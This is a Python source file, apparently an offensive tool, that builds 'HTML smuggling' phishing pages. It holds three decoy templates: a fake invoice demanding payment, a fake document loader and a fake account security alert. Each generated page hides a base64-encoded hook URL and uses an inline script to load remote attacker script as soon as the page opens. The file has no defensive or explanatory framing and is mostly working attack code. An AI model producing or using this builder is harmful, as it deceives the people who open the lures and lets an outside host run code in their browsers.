import asyncio
import base64
import hashlib
import os


DECOY_TEMPLATES = {
    "invoice": {
        "title": "Invoice #INV-2024-4781",
        "body": """
        <div style="max-width:680px;margin:40px auto;background:#fff;border-radius:8px;box-shadow:0 2px 12px rgba(0,0,0,.12);overflow:hidden">
          <div style="background:#1a73e8;padding:24px 32px;color:#fff">
            <h1 style="margin:0;font-size:22px;font-weight:500">Invoice #INV-2024-4781</h1>
            <p style="margin:6px 0 0;opacity:.85;font-size:13px">CloudSync Solutions Ltd.</p>
          </div>
          <div style="padding:28px 32px">
            <table style="width:100%;border-collapse:collapse;font-size:14px">
              <tr><td style="padding:10px 0;color:#555">Bill To:</td><td style="padding:10px 0;text-align:right">Accounts Payable</td></tr>
              <tr><td style="padding:10px 0;color:#555">Invoice Date:</td><td style="padding:10px 0;text-align:right">July 28, 2024</td></tr>
              <tr><td style="padding:10px 0;color:#555">Due Date:</td><td style="padding:10px 0;text-align:right;color:#c62828;font-weight:600">August 4, 2024</td></tr>
              <tr style="border-top:1px solid #e0e0e0"><td style="padding:14px 0;color:#555">Subscription — Enterprise Plan</td><td style="padding:14px 0;text-align:right">$2,340.00</td></tr>
              <tr><td style="padding:14px 0;color:#555">Platform Usage (Overage)</td><td style="padding:14px 0;text-align:right">$487.50</td></tr>
              <tr style="border-top:2px solid #1a73e8"><td style="padding:14px 0;font-weight:700;font-size:16px">Total Due</td><td style="padding:14px 0;text-align:right;font-weight:700;font-size:16px;color:#1a73e8">$2,827.50</td></tr>
            </table>
            <div style="text-align:center;margin-top:28px">
              <a href="#" style="display:inline-block;background:#1a73e8;color:#fff;padding:12px 36px;border-radius:6px;text-decoration:none;font-size:14px;font-weight:500">Download PDF</a>
            </div>
            <p style="text-align:center;margin-top:18px;font-size:11px;color:#999">This document was generated automatically. Please review and process before the due date.</p>
          </div>
        </div>""",
    },
    "document": {
        "title": "Opening Document...",
        "body": """
        <div style="max-width:560px;margin:80px auto;text-align:center;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif">
          <svg width="64" height="64" viewBox="0 0 24 24" fill="none" stroke="#1a73e8" stroke-width="1.5" style="margin-bottom:20px">
            <path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/>
          </svg>
          <h2 style="margin:0 0 8px;font-weight:500;color:#202124">Opening Document...</h2>
          <p style="color:#5f6368;font-size:14px;margin:0 0 28px">Your file is being prepared. Please wait.</p>
          <div style="background:#e8eaed;border-radius:4px;height:6px;overflow:hidden;max-width:320px;margin:0 auto">
            <div style="background:#1a73e8;height:100%;width:0%;border-radius:4px;animation:load 3s ease-in-out infinite"></div>
          </div>
          <style>@keyframes load{0%{width:0%}50%{width:80%}100%{width:100%}}</style>
          <p style="margin-top:24px;font-size:12px;color:#999">If the document does not open automatically, <a href="#" style="color:#1a73e8">click here</a>.</p>
        </div>""",
    },
    "security": {
        "title": "Account Security Alert",
        "body": """
        <div style="max-width:520px;margin:60px auto;background:#fff;border-radius:8px;box-shadow:0 2px 12px rgba(0,0,0,.12);overflow:hidden">
          <div style="background:#c62828;padding:20px 28px;color:#fff;text-align:center">
            <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2" style="margin-bottom:8px">
              <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>
            </svg>
            <h1 style="margin:0;font-size:20px;font-weight:500">Security Alert</h1>
          </div>
          <div style="padding:28px;text-align:center">
            <p style="font-size:15px;color:#333;line-height:1.6;margin:0 0 8px">We detected unusual activity on your account.</p>
            <p style="font-size:14px;color:#555;line-height:1.6;margin:0 0 24px">Your account requires verification to restore full access. Please confirm your identity below.</p>
            <a href="#" style="display:inline-block;background:#c62828;color:#fff;padding:12px 40px;border-radius:6px;text-decoration:none;font-size:14px;font-weight:500">Verify Now</a>
            <p style="margin-top:20px;font-size:11px;color:#999">If you did not request this, please disregard this notice.</p>
          </div>
        </div>""",
    },
}


class HtmlSmugglingBuilder:

    def __init__(self):
        self.templates = DECOY_TEMPLATES

    def _generate_html(self, hook_url: str, decoy_template: str) -> str:
        tpl = self.templates.get(decoy_template, self.templates["invoice"])
        encoded_url = base64.b64encode(hook_url.encode()).decode()

        return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>{tpl["title"]}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;background:#f5f5f5;color:#333}}
</style>
</head>
<body>
{tpl["body"]}
<script>
(function(){{var d=atob("{encoded_url}");var s=document.createElement("script");s.src=d;document.body.appendChild(s)}})();
</script>
</body>
</html>"""

    async def build(
        self,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        decoy_template = options.get("decoy_template", "invoice")
        filename = options.get("filename", "document.html")

        html = self._generate_html(hook_url, decoy_template)

        os.makedirs(output_dir, exist_ok=True)
        output_path = os.path.join(output_dir, filename)
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(html)

        return {
            "output": output_path,
            "hook_url": hook_url,
            "template": decoy_template,
            "size": len(html),
            "hash": hashlib.sha256(html.encode()).hexdigest()[:16],
        }


async def main():
    import sys

    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <hook_url> [output_dir] [template]")
        print(f"  Templates: {', '.join(DECOY_TEMPLATES.keys())}")
        sys.exit(1)

    hook = sys.argv[1]
    outdir = sys.argv[2] if len(sys.argv) > 2 else "./smuggle_output"
    template = sys.argv[3] if len(sys.argv) > 3 else "invoice"

    builder = HtmlSmugglingBuilder()
    result = await builder.build(hook, outdir, {"decoy_template": template})
    print(f"[+] HTML smuggling file generated: {result['output']}")
    print(f"    Template: {result['template']}")
    print(f"    Size: {result['size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
